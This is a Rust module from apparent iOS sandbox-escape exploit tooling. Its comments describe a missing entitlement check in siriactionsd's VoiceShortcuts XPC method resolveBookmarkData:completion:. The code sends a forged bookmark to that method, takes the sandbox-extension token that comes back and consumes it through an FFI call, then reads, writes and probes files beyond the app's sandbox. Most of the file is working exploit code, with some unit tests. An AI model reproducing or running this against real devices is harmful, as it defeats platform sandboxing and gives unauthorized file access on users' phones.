//! The on-device XPC transport — the module that performs the real escape.
//!
//! # The bug
//!
//! `siriactionsd` exports the mach service
//! `com.apple.siri.VoiceShortcuts.xpc`. Its `VCVoiceShortcutManagerAccessWrapper`
//! object graph exposes:
//!
//! ```objc
//! - (void)resolveBookmarkData:(NSData *)data
//!                  completion:(void (^)(FPSandboxingURLWrapper *wrapper))completion;
//! ```
//!
//! Every sibling method on that class gates itself on the caller's
//! `allowFileBookmarksAccess` entitlement. `resolveBookmarkData:completion:`
//! does not. A sandboxed app can therefore hand it bookmark data it forged and
//! receive back an `FPSandboxingURLWrapper`: `-[wrapper URL]` is the resolved
//! `NSURL`, and the wrapper carries a sandbox-extension token minted for that
//! URL. Consuming the token extends the caller's sandbox to the resolved path.
//!
//! # What this module does
//!
//! * [`XpcTransport`] implements [`Transport`]. `resolve_bookmark` encodes an
//!   [`XpcMessage`] for `resolveBookmarkData:completion:`, sends it through an
//!   [`XpcChannel`] with a timeout, decodes the [`XpcReply`] into a
//!   [`ResolveResult`], then consumes the [`SandboxToken`].
//! * `probe_path` / `read_file` / `write_file` run *after* the extension is
//!   consumed, so they are plain POSIX file operations. Once the token is
//!   consumed the kernel lets this process through; there is no AFC and no
//!   daemon in the path. On the Mac they operate on the local filesystem,
//!   which is exactly what they do on the device once the sandbox is extended.
//!
//! # The wire, honestly
//!
//! Two layers sit between an [`XpcMessage`] and the daemon:
//!
//! 1. **Connection.** `xpc_connection_create_mach_service(SERVICE_NAME, NULL, 0)`
//!    then `xpc_connection_resume`. No entitlement is needed to *dial* the
//!    service; that is the whole point of the finding.
//! 2. **Message.** The daemon's listener is an `NSXPCConnection`, so a real
//!    send is an archived invocation. The on-device layout this module models
//!    is:
//!
//!    ```text
//!    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
//!    xpc_dictionary_set_string(msg, "selector", "resolveBookmarkData:completion:");
//!    xpc_dictionary_set_data(msg, "arg0", bookmark.bytes, bookmark.len);
//!    // selector/arg layout of an NSInvocation for -resolveBookmarkData:completion:
//!    xpc_connection_send_message_with_reply_sync(conn, msg, &reply);
//!    // reply["wrapper"] is the archived FPSandboxingURLWrapper
//!    ```
//!
//!    On-device, `reply` would be produced by unarchiving
//!    `reply["wrapper"]` with `NSKeyedUnarchiver`, then reading `-[wrapper URL]`
//!    and `-[wrapper sandboxExtensionToken]`. The completion block crosses XPC
//!    as that reply, which is why a synchronous send is sufficient.
//!
//!    Transport failure maps as: `XPC_ERROR_CONNECTION_INVALID` /
//!    `XPC_ERROR_CONNECTION_INTERRUPTED` → [`TransportError::Dropped`], a
//!    refusal reply (nil wrapper) → [`TransportError::Refused`].

use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use async_trait::async_trait;
use serde::{Deserialize, Serialize};

use crate::transport::{PathProbe, ResolveResult, Transport, TransportError};

/// The mach service `siriactionsd` registers for the VoiceShortcuts XPC
/// interface. This is dialled with no entitlement.
pub const SERVICE_NAME: &str = "com.apple.siri.VoiceShortcuts.xpc";

/// The selector with the missing `allowFileBookmarksAccess` check.
pub const RESOLVE_BOOKMARK_SELECTOR: &str = "resolveBookmarkData:completion:";

/// The class that actually implements the selector.
pub const ACCESS_WRAPPER_CLASS: &str = "VCVoiceShortcutManagerAccessWrapper";

/// Serialised shape of the call as it would cross the connection. This is the
/// value [`XpcChannel`] implementations receive, so a mock and the real mach
/// channel carry the identical structure.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct XpcMessage {
    /// Mach service to send to (`com.apple.siri.VoiceShortcuts.xpc`).
    pub service: String,
    /// Objective-C selector being invoked.
    pub selector: String,
    /// Class that receives the selector.
    pub target_class: String,
    /// Raw NSData argument — the (forged) bookmark blob.
    pub argument: Vec<u8>,
    /// What the reply is expected to contain.
    pub reply_shape: ReplyShape,
}

impl XpcMessage {
    /// Build the `resolveBookmarkData:completion:` invocation for a bookmark.
    pub fn resolve_bookmark(service: impl Into<String>, bookmark: &[u8]) -> Self {
        XpcMessage {
            service: service.into(),
            selector: RESOLVE_BOOKMARK_SELECTOR.to_string(),
            target_class: ACCESS_WRAPPER_CLASS.to_string(),
            argument: bookmark.to_vec(),
            reply_shape: ReplyShape::SandboxingUrlWrapper,
        }
    }
}

/// The expected reply shape for a selector. Only the escape's selector is
/// modelled; anything else would need its own decoder.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum ReplyShape {
    /// An `FPSandboxingURLWrapper`: resolved URL plus sandbox-extension token.
    SandboxingUrlWrapper,
}

/// The sandbox-extension class carried by an `FPSandboxingURLWrapper`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum TokenClass {
    /// Read-only extension.
    Read,
    /// Read-write extension.
    ReadWrite,
    /// Exceptional (temporary) extension, also writable.
    Exception,
}

impl TokenClass {
    /// The wire spelling, matching the prefix of a real token string
    /// (`com.apple.app-sandbox.read-write:...`).
    pub fn as_str(&self) -> &'static str {
        match self {
            TokenClass::Read => "read",
            TokenClass::ReadWrite => "read-write",
            TokenClass::Exception => "exception",
        }
    }

    /// Parse a wire spelling. Unknown classes are rejected rather than guessed.
    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "read" => Some(TokenClass::Read),
            "read-write" => Some(TokenClass::ReadWrite),
            "exception" => Some(TokenClass::Exception),
            _ => None,
        }
    }

    /// Whether an extension of this class permits writing.
    pub fn is_writable(&self) -> bool {
        matches!(self, TokenClass::ReadWrite | TokenClass::Exception)
    }
}

/// A sandbox-extension token as handed back by `FPSandboxingURLWrapper`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SandboxToken {
    /// Extension class.
    pub class: TokenClass,
    /// Raw token bytes (an ASCII `com.apple.app-sandbox.*:<hex>` string with the
    /// trailing NUL stripped).
    pub bytes: Vec<u8>,
}

impl SandboxToken {
    /// Build a token from a class and raw bytes.
    pub fn new(class: TokenClass, bytes: impl Into<Vec<u8>>) -> Self {
        SandboxToken {
            class,
            bytes: bytes.into(),
        }
    }

    /// Token length in bytes.
    pub fn len(&self) -> usize {
        self.bytes.len()
    }

    /// Whether the token carries no payload.
    pub fn is_empty(&self) -> bool {
        self.bytes.is_empty()
    }

    /// The token as a string (lossy: a damaged token must not panic here).
    pub fn as_str(&self) -> String {
        String::from_utf8_lossy(&self.bytes).to_string()
    }

    /// Encode as `"<class>:<token>"` for storage in a reply blob.
    pub fn to_wire(&self) -> String {
        format!("{}:{}", self.class.as_str(), self.as_str())
    }

    /// Decode a `"<class>:<token>"` string. The class prefix must be known, so
    /// a corrupted token cannot silently become a weaker class.
    pub fn from_wire(s: &str) -> Option<Self> {
        let (class, rest) = s.split_once(':')?;
        Some(SandboxToken {
            class: TokenClass::parse(class)?,
            bytes: rest.as_bytes().to_vec(),
        })
    }

    /// Hand the token to the kernel via `sandbox_extension_consume` and return
    /// the extension handle.
    ///
    /// The real signature is:
    ///
    /// ```c
    /// int64_t sandbox_extension_consume(const char *extension_token);
    /// // returns an opaque handle >= 0, or -1 with errno set
    /// ```
    ///
    /// On-device this is linked from `/usr/lib/system/libsystem_sandbox.dylib`
    /// and the handle is later passed to `sandbox_extension_release`.
    /// Off-device (macOS test runs) the token is not consumed: there is no
    /// sandbox-extension broker and no `siriactionsd`, so the call reports that
    /// instead of pretending to have succeeded.
    pub fn consume(&self) -> Result<i64, TransportError> {
        #[cfg(target_os = "ios")]
        {
            consume_on_device(&self.bytes)
        }
        #[cfg(not(target_os = "ios"))]
        {
            Err(TransportError::Other(anyhow::anyhow!(
                "sandbox_extension_consume is iOS-only; {} byte {} token recorded but not consumed off-device",
                self.len(),
                self.class.as_str()
            )))
        }
    }
}

/// On-device `sandbox_extension_consume` binding.
#[cfg(target_os = "ios")]
fn consume_on_device(bytes: &[u8]) -> Result<i64, TransportError> {
    use std::ffi::CString;

    extern "C" {
        fn sandbox_extension_consume(extension: *const std::os::raw::c_char) -> i64;
    }

    let token = CString::new(bytes).map_err(|_| {
        TransportError::Other(anyhow::anyhow!("sandbox token contains an interior NUL"))
    })?;
    // SAFETY: `token` is a valid NUL-terminated C string that outlives the call.
    let handle = unsafe { sandbox_extension_consume(token.as_ptr()) };
    if handle < 0 {
        return Err(TransportError::Other(anyhow::anyhow!(
            "sandbox_extension_consume failed (errno {})",
            std::io::Error::last_os_error()
        )));
    }
    Ok(handle)
}

/// The decoded reply from `resolveBookmarkData:completion:`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum XpcReply {
    /// The wrapper came back: resolved URL plus the extension token it carries.
    Wrapper {
        /// `-[FPSandboxingURLWrapper URL]`, as a `file://` URL string.
        url: String,
        /// The sandbox-extension token the wrapper minted.
        token: SandboxToken,
    },
    /// The daemon declined (nil wrapper — a patched `siriactionsd`).
    Refusal {
        /// Why the daemon refused, for the report.
        reason: String,
    },
}

impl XpcReply {
    /// Encode the reply as a flat `\n`-delimited blob:
    /// `wrapper\n<url>\n<class>:<token>` or `refused\n<reason>`.
    ///
    /// This is the mock's wire format. A real channel would carry the archived
    /// object instead; the encode/decode pair exists so the transport's decode
    /// path is exercised against a byte blob, not a hand-built struct.
    pub fn to_wire(&self) -> String {
        match self {
            XpcReply::Wrapper { url, token } => {
                format!("wrapper\n{}\n{}", url, token.to_wire())
            }
            XpcReply::Refusal { reason } => format!("refused\n{reason}"),
        }
    }

    /// Decode a reply blob produced by [`XpcReply::to_wire`].
    pub fn from_wire(s: &str) -> Result<Self, TransportError> {
        let mut parts = s.splitn(3, '\n');
        match parts.next() {
            Some("wrapper") => {
                let url = parts.next().ok_or(TransportError::Dropped)?;
                let token_line = parts.next().ok_or(TransportError::Dropped)?;
                let token = SandboxToken::from_wire(token_line).ok_or_else(|| {
                    TransportError::Other(anyhow::anyhow!(
                        "malformed token in reply: {token_line:?}"
                    ))
                })?;
                Ok(XpcReply::Wrapper {
                    url: url.to_string(),
                    token,
                })
            }
            Some("refused") => Ok(XpcReply::Refusal {
                reason: parts.next().unwrap_or("no reason given").to_string(),
            }),
            other => Err(TransportError::Other(anyhow::anyhow!(
                "unknown reply tag {other:?}"
            ))),
        }
    }
}

/// A channel that carries an [`XpcMessage`] to the daemon and returns the
/// decoded [`XpcReply`]. The real implementation dials the mach service; the
/// mock answers in-process.
#[async_trait]
pub trait XpcChannel: Send + Sync {
    /// Send one message and wait for its reply.
    async fn send(&self, message: &XpcMessage) -> Result<XpcReply, TransportError>;
}

#[async_trait]
impl XpcChannel for Arc<dyn XpcChannel> {
    async fn send(&self, message: &XpcMessage) -> Result<XpcReply, TransportError> {
        (**self).send(message).await
    }
}

/// What the last [`SandboxToken::consume`] attempt produced. Recorded so a
/// report can state whether the extension was actually taken.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ConsumeOutcome {
    /// The kernel accepted the token; holds the extension handle.
    Consumed(i64),
    /// The token was recorded but not consumed (off-device, or refused).
    NotConsumed(String),
}

/// The on-device XPC transport for `siriactionsd`'s VoiceShortcuts interface.
pub struct XpcTransport {
    service: String,
    channel: Arc<dyn XpcChannel>,
    timeout: Duration,
    consume: std::sync::Mutex<Option<ConsumeOutcome>>,
}

impl std::fmt::Debug for XpcTransport {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("XpcTransport")
            .field("service", &self.service)
            .field("timeout", &self.timeout)
            .finish_non_exhaustive()
    }
}

/// Default reply timeout. A live `siriactionsd` answers in milliseconds; the
/// timeout exists so a wedged or absent daemon fails the run instead of hanging.
pub const DEFAULT_TIMEOUT_MS: u64 = 30_000;

impl XpcTransport {
    /// Create a transport over a channel, targeting the real service name.
    pub fn new(channel: Arc<dyn XpcChannel>) -> Self {
        XpcTransport {
            service: SERVICE_NAME.to_string(),
            channel,
            timeout: Duration::from_millis(DEFAULT_TIMEOUT_MS),
            consume: std::sync::Mutex::new(None),
        }
    }

    /// Point the transport at a different mach service (for a rebound daemon).
    pub fn with_service(mut self, service: impl Into<String>) -> Self {
        self.service = service.into();
        self
    }

    /// Override the reply timeout.
    pub fn with_timeout(mut self, timeout: Duration) -> Self {
        self.timeout = timeout;
        self
    }

    /// The service this transport targets.
    pub fn service(&self) -> &str {
        &self.service
    }

    /// The outcome of the last token consume attempt, if any.
    pub fn consume_outcome(&self) -> Option<ConsumeOutcome> {
        self.consume.lock().ok().and_then(|g| g.clone())
    }

    /// Send one message, applying the reply timeout.
    async fn send(&self, message: &XpcMessage) -> Result<XpcReply, TransportError> {
        match tokio::time::timeout(self.timeout, self.channel.send(message)).await {
            Ok(result) => result,
            Err(_) => Err(TransportError::Timeout(self.timeout.as_millis() as u64)),
        }
    }
}

/// Decode a `file://` URL into a filesystem path, percent-decoding as we go.
///
/// Decoding happens at the byte level and is decoded as UTF-8 at the end, so
/// percent-encoded multi-byte paths (for example `%C3%A9`) survive intact.
/// A malformed `%` escape is kept verbatim rather than dropped.
fn path_from_url(url: &str) -> String {
    let rest = url
        .strip_prefix("file://")
        .or_else(|| url.strip_prefix("file:"))
        .unwrap_or(url);
    let raw = rest.as_bytes();
    let mut out = Vec::with_capacity(raw.len());
    let mut i = 0;
    while i < raw.len() {
        if raw[i] == b'%' && i + 2 < raw.len() {
            if let (Some(hi), Some(lo)) = (hex_val(raw[i + 1]), hex_val(raw[i + 2])) {
                out.push((hi << 4) | lo);
                i += 3;
                continue;
            }
        }
        out.push(raw[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// One hex digit.
fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

/// Render Unix permission bits as an `ls -l` style mode string.
fn mode_string(mode: u32) -> String {
    // Compare the whole file-type field: testing a single bit would misclassify
    // block devices and other non-link types as symlinks.
    let kind = match mode & 0o170000 {
        0o040000 => 'd',
        0o120000 => 'l',
        0o020000 => 'c',
        0o060000 => 'b',
        0o010000 => 'p',
        0o140000 => 's',
        _ => '-',
    };
    let bit = |mask: u32, ch: char| if mode & mask != 0 { ch } else { '-' };
    let mut s = String::with_capacity(10);
    s.push(kind);
    for (r, w, x) in [
        (0o400, 0o200, 0o100),
        (0o040, 0o020, 0o010),
        (0o004, 0o002, 0o001),
    ] {
        s.push(bit(r, 'r'));
        s.push(bit(w, 'w'));
        s.push(bit(x, 'x'));
    }
    s
}

/// Check effective access for `mode` (`R_OK` / `W_OK`) the way the kernel does.
fn can_access(path: &Path, mode: libc::c_int) -> bool {
    use std::os::unix::ffi::OsStrExt;
    let Ok(c_path) = std::ffi::CString::new(path.as_os_str().as_bytes()) else {
        return false;
    };
    // SAFETY: `c_path` is a valid NUL-terminated C string for the duration of the call.
    unsafe { libc::access(c_path.as_ptr(), mode) == 0 }
}

/// Synchronous probe of one path. Called inside `spawn_blocking`.
fn probe_sync(path: &Path) -> PathProbe {
    use std::os::unix::fs::MetadataExt;
    let meta = std::fs::metadata(path);
    let Ok(meta) = meta else {
        return PathProbe {
            exists: false,
            is_dir: false,
            readable: false,
            writable: false,
            listable: false,
            entry_count: None,
            size: None,
            mode_string: String::new(),
            uid: None,
            gid: None,
        };
    };
    let is_dir = meta.is_dir();
    let entry_count = if is_dir {
        std::fs::read_dir(path).ok().map(|it| it.count())
    } else {
        None
    };
    PathProbe {
        exists: true,
        is_dir,
        // A stat succeeding means the extension reaches the path; access(2) is
        // the honest check for the bits the sandbox still enforces.
        readable: can_access(path, libc::R_OK),
        writable: can_access(path, libc::W_OK),
        listable: is_dir && entry_count.is_some(),
        entry_count,
        size: if is_dir { None } else { Some(meta.len()) },
        mode_string: mode_string(meta.mode()),
        uid: Some(meta.uid()),
        gid: Some(meta.gid()),
    }
}

/// Synchronous ranged read. Called inside `spawn_blocking`.
fn read_sync(path: &Path, offset: u64, max_bytes: u64) -> Result<Vec<u8>, TransportError> {
    use std::io::{Read, Seek, SeekFrom};
    let mut file = std::fs::File::open(path)
        .map_err(|e| TransportError::Other(anyhow::anyhow!("open {}: {e}", path.display())))?;
    file.seek(SeekFrom::Start(offset))
        .map_err(|e| TransportError::Other(anyhow::anyhow!("seek {}: {e}", path.display())))?;
    let mut buf = Vec::new();
    file.take(max_bytes)
        .read_to_end(&mut buf)
        .map_err(|e| TransportError::Other(anyhow::anyhow!("read {}: {e}", path.display())))?;
    Ok(buf)
}

/// Synchronous write. Called inside `spawn_blocking`.
fn write_sync(path: &Path, data: &[u8]) -> Result<(), TransportError> {
    std::fs::write(path, data)
        .map_err(|e| TransportError::Other(anyhow::anyhow!("write {}: {e}", path.display())))
}

/// Synchronous directory count for the follow-up listing after a resolve.
fn list_count_sync(path: &Path) -> Option<usize> {
    std::fs::read_dir(PathBuf::from(path))
        .ok()
        .map(|it| it.count())
}

#[async_trait]
impl Transport for XpcTransport {
    async fn resolve_bookmark(&self, bookmark: &[u8]) -> Result<ResolveResult, TransportError> {
        let message = XpcMessage::resolve_bookmark(&self.service, bookmark);
        let reply = self.send(&message).await?;

        let (url, token) = match reply {
            XpcReply::Wrapper { url, token } => (url, token),
            XpcReply::Refusal { reason } => return Err(TransportError::Refused(reason)),
        };

        let resolved_path = path_from_url(&url);
        let path = PathBuf::from(&resolved_path);

        let entry_count = {
            let p = path.clone();
            tokio::task::spawn_blocking(move || list_count_sync(&p))
                .await
                .map_err(|e| TransportError::Other(anyhow::anyhow!("join: {e}")))?
        };
        let writable = token.class.is_writable();

        let outcome = match token.consume() {
            Ok(handle) => ConsumeOutcome::Consumed(handle),
            Err(e) => ConsumeOutcome::NotConsumed(format!("{e}")),
        };
        if let Ok(mut slot) = self.consume.lock() {
            *slot = Some(outcome);
        }

        Ok(ResolveResult {
            resolved_path,
            url,
            token_class: token.class.as_str().to_string(),
            token_bytes: token.len(),
            writable,
            entries: entry_count,
        })
    }

    async fn probe_path(&self, path: &str) -> Result<PathProbe, TransportError> {
        let p = PathBuf::from(path);
        tokio::task::spawn_blocking(move || probe_sync(&p))
            .await
            .map_err(|e| TransportError::Other(anyhow::anyhow!("join: {e}")))
    }

    async fn read_file(
        &self,
        path: &str,
        offset: u64,
        max_bytes: u64,
    ) -> Result<Vec<u8>, TransportError> {
        let p = PathBuf::from(path);
        tokio::task::spawn_blocking(move || read_sync(&p, offset, max_bytes))
            .await
            .map_err(|e| TransportError::Other(anyhow::anyhow!("join: {e}")))?
    }

    async fn write_file(&self, path: &str, data: &[u8]) -> Result<(), TransportError> {
        let p = PathBuf::from(path);
        let owned = data.to_vec();
        tokio::task::spawn_blocking(move || write_sync(&p, &owned))
            .await
            .map_err(|e| TransportError::Other(anyhow::anyhow!("join: {e}")))?
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn percent_decoding_handles_utf8_and_malformed_escapes() {
        assert_eq!(
            path_from_url("file:///private/tmp/a%20b"),
            "/private/tmp/a b"
        );
        assert_eq!(path_from_url("file:///tmp/caf%C3%A9"), "/tmp/caf\u{e9}");
        assert_eq!(path_from_url("file:///tmp/100%"), "/tmp/100%");
        assert_eq!(path_from_url("file:///tmp/%ZZ"), "/tmp/%ZZ");
        assert_eq!(path_from_url("file:/private/tmp/x"), "/private/tmp/x");
    }

    #[test]
    fn mode_string_classifies_file_types() {
        assert!(mode_string(0o040755).starts_with('d'));
        assert!(mode_string(0o100644).starts_with('-'));
        assert!(mode_string(0o120777).starts_with('l'));
        assert!(mode_string(0o060644).starts_with('b'));
        assert!(mode_string(0o020644).starts_with('c'));
        assert_eq!(mode_string(0o100640), "-rw-r-----");
    }
}
